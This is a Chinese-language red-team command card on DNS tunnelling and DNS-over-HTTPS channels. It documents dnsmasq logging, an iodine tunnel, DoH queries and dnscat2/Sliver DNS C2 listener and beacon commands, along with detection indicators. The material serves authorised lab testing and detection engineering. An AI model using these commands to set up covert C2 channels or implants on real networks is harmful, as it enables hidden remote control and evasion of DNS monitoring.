# DNS/DoH 通道（R-C2-09）

- 服务：DNS 隧道、DNS 查询日志与 DNS-over-HTTPS 通道 ｜ 端口：`<DNS_PORT>`、`<DOH_PORT>`、`<HTTP_PORT>` ｜ 动作：验证 dnsmasq 查询日志基线、iodine 本地 DNS 隧道、DoH JSON 与线格式查询、抓包观测长标签查询，并核对 dnscat2/Sliver DNS listener 配置边界 ｜ 工具：`dnsmasq`、`iodine`/`iodined`、`dig`、`curl`、`python3`（`dnslib`）、`tcpdump`、`tshark`、`jq`；`dnscat2`、Sliver DNS listener 文档对照 ｜ 适用系统与版本：Kali GNU/Linux Rolling（WSL2），dnsmasq、iodine/iodined 0.7.0、dig 9.20.31、curl 8.22.0、TShark 4.6.9、tcpdump 4.99.6、Python 3.14（dnslib）；dnscat2 与 Sliver 按上游文档核对 ｜ 前提：仅在自建隔离网络或明确授权环境使用 DNS 通道；iodine 需要 root 创建 TUN 并绑定 DNS 端口，结束时删除 TUN、停止本次启动的进程；不得把测试口令、真实域名或运行日志提交仓库 ｜ 占位符：`<DNS_SERVER>`、`<DNS_PORT>`、`<DNSMASQ_CONF>`、`<DNS_LOG>`、`<DNSMASQ_PID>`、`<TUN_DEVICE>`、`<CLIENT_TUN_DEVICE>`、`<IODINED_PID>`、`<TUNNEL_IP>`、`<TUNNEL_CLIENT_IP>`、`<TUNNEL_DOMAIN>`、`<TUNNEL_PASSWORD>`、`<QUERY_NAME>`、`<RANDOM_LABEL>`、`<PCAP_FILE>`、`<DOH_SERVER>`、`<DOH_PORT>`、`<DOH_PATH>`、`<DOH_LOG>`、`<CA_FILE>`、`<DOH_NAME>`、`<DOH_QUERY_BIN>`、`<DOH_REPLY_BIN>`、`<DNSCAT2_DIR>`、`<SHARED_SECRET>`、`<JOB_ID>`、`<BEACON_SECONDS>`、`<JITTER_SECONDS>`、`<DOH_SERVER_SCRIPT>` ｜ 证据状态：靶场实测

## dnsmasq 查询基线与日志

`dnsmasq --conf-file=<DNSMASQ_CONF> --pid-file=<DNSMASQ_PID> --keep-in-foreground`
条件：在隔离主机上启动本地 DNS 服务时使用；配置需包含 `listen-address=<DNS_SERVER>`、`port=<DNS_PORT>`、`no-resolv`、`no-hosts`、`local=/<TUNNEL_DOMAIN>/`、`log-queries` 与 `log-facility=<DNS_LOG>`，并针对测试名配置 `address` 或 `txt-record`。
作用：启动只服务隔离测试域的 DNS 进程并写入查询日志；日志中可看到 `query[A]`、`query[TXT]` 与 `config ... is ...` 记录，作为 DNS 隧道检测的基线。
`dig @<DNS_SERVER> -p <DNS_PORT> <QUERY_NAME> A +short`
条件：验证 dnsmasq 正常解析路径时使用；替换为隔离环境内的测试域名，不要查询外部真实资产。
作用：返回配置的测试 A 记录地址；本地隔离靶场中输出预期的回环测试地址，确认 DNS 服务可达且未被上游缓存影响。
`dig @<DNS_SERVER> -p <DNS_PORT> <QUERY_NAME> TXT +short`
条件：核对 TXT 记录返回与查询类型差异时使用；dnsmasq 需预先配置 `txt-record` 或等价记录。
作用：返回带引号的测试 TXT 值；TXT 与 NULL 等记录常被隧道工具用于承载编码数据，日志中会留下对应查询类型。
`dig @<DNS_SERVER> -p <DNS_PORT> missing.<TUNNEL_DOMAIN> A +noall +comments | grep -E 'status|flags'`
条件：需要记录不存在名称的响应状态时使用；隔离配置中 `local=/<TUNNEL_DOMAIN>/` 会把未配置名称返回为 NXDOMAIN。
作用：查看响应头中的 `status` 与 `flags`；实测返回 `NXDOMAIN`，用于与隧道探测时的大量不存在子域查询基线对照。
`grep -E 'query\[|config ' <DNS_LOG> | tail -n 8`
条件：需要确认查询已落入本地日志并检查查询类型、名称与应答来源时使用；日志路径与格式取决于 dnsmasq 版本和配置。
作用：提取最近的查询与配置匹配记录；实测可同时看到 A/TXT 查询、名称匹配和 `NXDOMAIN` 记录。
`dig @<DNS_SERVER> -p <DNS_PORT> <RANDOM_LABEL>.<TUNNEL_DOMAIN> A +short`
条件：仅用于观察长随机标签查询在本地日志与抓包中的表现；不要对未授权 DNS 服务器或生产域做批量随机查询。
作用：发送一个高熵子域查询；隔离环境下返回空并产生 NXDOMAIN 日志，长随机标签、高查询频率与单一父域是 DNS 隧道的重要线索。

## iodine 本地 DNS 隧道

`iodined -f -l <DNS_SERVER> -p <DNS_PORT> -P <TUNNEL_PASSWORD> -d <TUN_DEVICE> -F <IODINED_PID> <TUNNEL_IP>/24 <TUNNEL_DOMAIN>`
条件：在隔离环境启动 DNS 隧道服务端时使用；需要 root、可用 TUN 设备与空闲的 UDP DNS 端口，口令通过占位符注入，结束后按 PID 停止并删除 TUN 设备。
作用：创建隧道 TUN 设备、分配服务端隧道地址并监听指定域的 DNS 查询；实测日志出现 `Opened <设备>`、`Listening to dns for domain`，客户端连接后出现 `login` 与 `pkt` 记录。
`iodine -f -r -I 1 -P <TUNNEL_PASSWORD> -d <CLIENT_TUN_DEVICE> <DNS_SERVER> <TUNNEL_DOMAIN>`
条件：客户端在隔离主机连接同一测试域时使用；`-r` 跳过 raw UDP 模式以强制走 DNS 查询，方便观察解析日志，`-I 1` 缩短探测间隔，仅用于短时本地测试。
作用：建立客户端 TUN 设备并输出协商过程；实测输出包括 `Using DNS type NULL queries`、`Switching upstream to codec Base128`、`Connection setup complete, transmitting data`，客户端隧道地址分配到服务端同网段。
`ping -c 1 -W 2 <TUNNEL_IP>`
条件：已建立客户端 TUN 且两端地址配置正确时用于验证隧道数据面；仅对本次演练创建的隧道地址执行。
作用：经 TUN 接口向服务端隧道地址发送 ICMP；实测 `1 packets transmitted, 1 received, 0% packet loss`，服务端日志出现 `PING pkt from user`，证明 DNS 承载的数据面可用。
`tcpdump -i lo -nn -U -w <PCAP_FILE> 'udp port <DNS_PORT>'`
条件：在隔离回环抓包并记录 iodine 握手与查询时使用；需要 root 或抓包权限，另开终端运行，仅抓指定测试端口。
作用：保存 DNS 隧道握手期间的 UDP 报文；iodine 默认会在登录后切换到 raw UDP 模式，若要保持纯 DNS 观察应在客户端加 `-r`，否则抓包只覆盖初始 DNS 协商阶段。
`tshark -r <PCAP_FILE> -Y 'dns.flags.response==0' -T fields -e frame.number -e dns.qry.name | cut -c1-100 | head -n 12`
条件：pcap 包含 iodine 客户端发出的 DNS 查询时使用；部分编码标签含有非可打印字节，TShark 显示可能出现替换字符，只截取前缀用于观察长度和结构。
作用：列出查询帧号与查询名；实测可见多个位于 `<TUNNEL_DOMAIN>` 下的长随机/编码标签，随协商阶段出现不同长度，是识别 DNS 隧道的直接网络层证据。
`tshark -r <PCAP_FILE> -Y 'dns.flags.response==0' -T fields -e dns.qry.name | awk '{print length($0)}' | sort -n | uniq -c | tail -n 5`
条件：需要统计查询名长度分布、与正常业务域名长度对比时使用；样本需覆盖完整隧道阶段并标注抓包时间窗。
作用：按长度汇总查询名数量；隔离实测出现 200 字节以上的长名称，明显高于普通站点名称，可作为检测规则中名称长度、熵值与查询类型组合的输入。
`kill "$(cat <IODINED_PID>)" 2>/dev/null; ip link del <TUN_DEVICE> 2>/dev/null; ip link del <CLIENT_TUN_DEVICE> 2>/dev/null`
条件：演练结束后清理本次创建的 iodine 服务端与 TUN 设备时使用；只删除本次记录 PID 和本次命名的设备，先核对再执行。
作用：停止服务端并移除两端隧道接口；应确认进程退出、监听端口关闭且 TUN 设备消失，避免遗留后台进程或路由。

## DoH 查询与日志

`python3 <DOH_SERVER_SCRIPT>`
条件：启动自建隔离 DoH 服务端时使用；脚本使用测试 CA 签发的证书加载 `<DOH_SERVER>` 的 TLS 证书/私钥，监听 `<DOH_PORT>`，仅处理 `<DOH_PATH>` 并记录请求到 `<DOH_LOG>`；测试 CA 和私钥不得提交。
作用：提供本地 DoH 端点，支持 `Accept: application/dns-json` 的 GET 查询与 `application/dns-message` 的 POST 线格式查询；实测日志记录路径、查询名、类型与请求体长度。
`curl -sS --cacert <CA_FILE> -H 'accept: application/dns-json' 'https://<DOH_SERVER>:<DOH_PORT>/<DOH_PATH>?name=<QUERY_NAME>&type=A' | jq -c '{Status,Answer}'`
条件：核对 DoH JSON 接口响应时使用；`<CA_FILE>` 为测试 CA 证书，生产环境应使用系统信任链或组织 CA。
作用：返回 DNS JSON 响应并提取状态与 Answer；隔离实测输出 `Status` 为 0、Answer 含测试 A 记录，便于与普通 DNS 查询结果交叉核对。
`python3 -c "from dnslib import DNSRecord; open('<DOH_QUERY_BIN>','wb').write(DNSRecord.question('<QUERY_NAME>','A').pack())"`
条件：需要构造 DoH POST 所需的二进制 DNS 查询报文时使用；`<DOH_QUERY_BIN>` 是隔离目录中的临时文件，不纳入版本库。
作用：用 dnslib 生成 DNS 线格式查询文件；随后通过 DoH POST 发送并解析响应，验证非 JSON 的线格式通道。
`curl -sS --cacert <CA_FILE> -H 'Content-Type: application/dns-message' -H 'Accept: application/dns-message' --data-binary @<DOH_QUERY_BIN> https://<DOH_SERVER>:<DOH_PORT>/<DOH_PATH> -o <DOH_REPLY_BIN> -w 'code=%{http_code} ct=%{content_type} size=%{size_download}\n'`
条件：DoH 服务端已实现 POST 线格式响应时使用；检查响应码与 `Content-Type`，不要把无法解析的响应当作有效 DNS 应答。
作用：发送二进制 DNS 查询并保存响应；隔离实测返回 `code=200`、`ct=application/dns-message` 与响应长度，响应文件可用 dnslib 解析出 A 记录。
`python3 -c "from dnslib import DNSRecord; print(DNSRecord.parse(open('<DOH_REPLY_BIN>','rb').read()).rr)"`
条件：需要验证 DoH 线格式响应内容时使用；若上游返回错误或截断，解析会抛异常，应检查服务端日志与 HTTP 响应体。
作用：解析响应文件并打印资源记录；隔离实测打印出测试 A 记录，和普通 DNS 查询一致。
`curl -sS --cacert <CA_FILE> --doh-url https://<DOH_SERVER>:<DOH_PORT>/<DOH_PATH> http://<DOH_NAME>:<HTTP_PORT>/`
条件：需要验证客户端通过 DoH 解析名称并访问测试 HTTP 服务时使用；测试 DoH 服务端对 `<DOH_NAME>` 返回测试地址，本地 HTTP 服务返回固定测试正文；仅用于隔离环境。
作用：curl 通过指定 DoH URL 解析 `<DOH_NAME>` 并请求测试站点；隔离实测返回测试正文，DoH 日志出现 POST 请求，说明浏览器/客户端 DNS-over-HTTPS 流量可完全绕开本地明文 DNS 日志。
`grep '/dns-query' <DOH_LOG> | tail -n 6`
条件：需要确认 DoH 请求已到达自建端点并区分 GET/POST 时使用；日志路径写在测试脚本中，输出中的客户端地址与查询内容应根据环境脱敏。
作用：查看 GET/POST 方法、路径与内容类型；隔离实测同时出现 JSON GET 与多次 `application/dns-message` POST，可与 TLS 抓包、代理日志和终点日志关联分析。

## dnscat2 与 Sliver DNS listener（文档核对）

`ruby <DNSCAT2_DIR>/dnscat2.rb --dns host=<DNS_SERVER>,port=<DNS_PORT>,domain=<TUNNEL_DOMAIN> --secret=<SHARED_SECRET>`
条件：本机未安装 dnscat2，按上游 `server/dnscat2.rb` 文档核对；仅在隔离环境或授权测试域使用，需 Ruby 依赖与可解析到测试 DNS 服务的域名，`--dns` 使用逗号分隔的 `host`/`port`/`domain` 键值对。
作用：启动 dnscat2 服务端监听指定 DNS 端口与域并设置共享密钥；服务端输出客户端连接所需的密钥信息，客户端可据此建立控制会话；实际参数以所用版本 `--help` 为准。
`<DNSCAT2_DIR>/client/dnscat --dns server=<DNS_SERVER>,port=<DNS_PORT>,domain=<TUNNEL_DOMAIN> --secret=<SHARED_SECRET>`
条件：本机未安装 dnscat2 客户端，按上游客户端用法文档核对；仅用于本地隔离演练，不要指向真实公网域名，先确认 `--ping` 与解析路径。
作用：客户端通过指定 DNS 服务器和域发送查询并携带共享密钥；实际使用时先执行 `--ping` 检查通道可达，再进行会话测试，观察查询类型、名称长度和响应方向。
`dns --domains <TUNNEL_DOMAIN>. --lhost <DNS_SERVER> --lport <DNS_PORT>`
条件：本机未安装 Sliver，按 Sliver 官方 DNS C2 文档与客户端命令源码核对；FQDN 末尾点号按官方文档保留，仅用于隔离授权环境。
作用：在 Sliver 控制台启动 DNS listener job；官方文档显示成功启动后返回 `Successfully started job #<JOB_ID>`，可用 `jobs` 查看 job 列表并核对协议/端口。
`generate beacon --dns <TUNNEL_DOMAIN>. --seconds <BEACON_SECONDS> --jitter <JITTER_SECONDS>`
条件：按 Sliver 官方 DNS C2 文档核对；仅在授权隔离环境生成测试 implant，不要把域名配置到公网权威 DNS，生成参数需与 listener 域一致。
作用：生成使用指定 DNS 父域的 beacon；DNS C2 依赖权威 DNS 委派（如 `NS`/`A` 记录指向测试 DNS 服务），实际域名结构和 TTL 需按官方文档核对，DNS 查询日志与抓包可作为验证依据。

## 预期输出与失败分支

- dnsmasq 正常时 `dig` 返回预期 A/TXT 值，未知名称返回 NXDOMAIN，日志中同时出现查询名称和 `config ... is ...`；端口被占用、配置文件语法错误或绑定地址不可用时 dnsmasq 启动失败，应按 stderr 修复后重试。
- iodine 服务端成功时日志出现监听域名和 TUN 地址，客户端输出 `Connection setup complete` 且 `ping <TUNNEL_IP>` 无丢包；缺少 `CAP_NET_ADMIN`/TUN 设备、端口被其他 DNS 服务占用、口令不一致或客户端无法触达服务端时连接会在协商阶段超时或退出。默认 raw UDP 模式会让 pcap 只看到初始 DNS 协商，需要纯 DNS 观察时使用 `-r` 并在停止后删除两端 TUN。
- DoH JSON 查询应返回 `Status` 和 `Answer`，POST 查询应返回 `Content-Type: application/dns-message` 且能被 dnslib 解析；证书 SAN 不匹配、CA 未被 `--cacert` 指定、服务端未监听或 POST 路由缺失会分别出现 TLS 校验失败、连接拒绝或 4xx/5xx。`curl --doh-url` 需要 DoH 返回有效 A 记录且本地 HTTP 服务可达，否则会显示解析失败或连接错误。
- `dnscat2` 与 Sliver 命令未在本地安装执行，属于文档核对分支；实际版本参数、域名委派和权限要求可能变化，不能把本卡文档命令当作已实测结果。DNS 隧道流量可能被出站 DNS 策略、EDNS 限制、响应大小限制或权威 DNS 配置阻断，不能仅凭失败判断工具不可用。
- 观测数据中的长标签、TXT/NULL 查询和 NXDOMAIN 也可能来自正常 CDN 校验、邮件认证、DNS 日志采集或异常重试；需要结合父域集中度、查询频率、客户端进程和授权清单判断，禁止对未授权域名进行批量探测。

## 对应检测观测

- 网络侧关注：单一父域下大量高熵子域查询、查询名长度接近 DNS 标签/报文上限、NULL/TXT/MX/CNAME 等非寻常查询类型、连续 NXDOMAIN、查询/响应大小模式、短间隔交互；dnsmasq 日志、解析器审计与抓包字段见 [C2流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)、[Suricata流量检测](../../../../检测响应/Suricata流量检测/README.md) 与 [Zeek隧道与封装](../../../Zeek日志/Zeek隧道与封装/说明.md)。
- DoH 场景关注客户端到 `<DOH_SERVER>:<DOH_PORT>` 的长连接、TLS 指纹与 SNI、HTTP `POST /dns-query` 的 `Content-Type: application/dns-message`（在终点或解密代理可见）、以及明文 DNS 日志突然缺失但主机仍能解析域名的差异；TLS 加密流量本身不代表恶意，CDN/浏览器 DoH 也会出现类似流量。
- 主机侧关注 `iodined`/`iodine` 进程、TUN 设备、`ip link` 变化、`/etc/resolv.conf` 或 DNS 转发配置、临时抓包/脚本和日志文件；清理后核对进程、监听与设备是否残留，并遵守 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)。相关封装与隧道边界见 [隧道工具](隧道工具.md) 与 [SSH隧道](SSH隧道.md)。

## 来源与许可

- 本卡为原创，采用 MIT 许可。dnsmasq 查询日志、iodine/iodined 本地隧道与抓包、DoH JSON/线格式查询及 curl `--doh-url` 链路在 Kali GNU/Linux Rolling（WSL2）本地授权隔离环境中执行并记录；dnscat2 与 Sliver DNS listener 命令按上游文档/源码核对，未在本机安装执行，单独标为文档核对分支。
- 工具来源与许可：iodine（BSD 风格许可，许可以上游为准）、dnsmasq（GPL 系列）、dnscat2（许可以上游仓库为准）、Sliver（GPL-3.0）、dnslib（BSD 风格许可）、dig/BIND（ISC 许可）、curl（curl 许可）、TShark/Wireshark 与 tcpdump（GPL/BSD 风格，按上游）、Python（PSF 许可）。上游文档：dnscat2 `server/dnscat2.rb` 与 README、Sliver 官方 DNS C2 文档及 `client/command/jobs/dns.go`；仅记录命令用法与观测方法，不嵌入第三方源码。相关入口见 [C2命令卡 README](README.md) 与 [RED-HANDOFF](../../../../../RED-HANDOFF.md)。
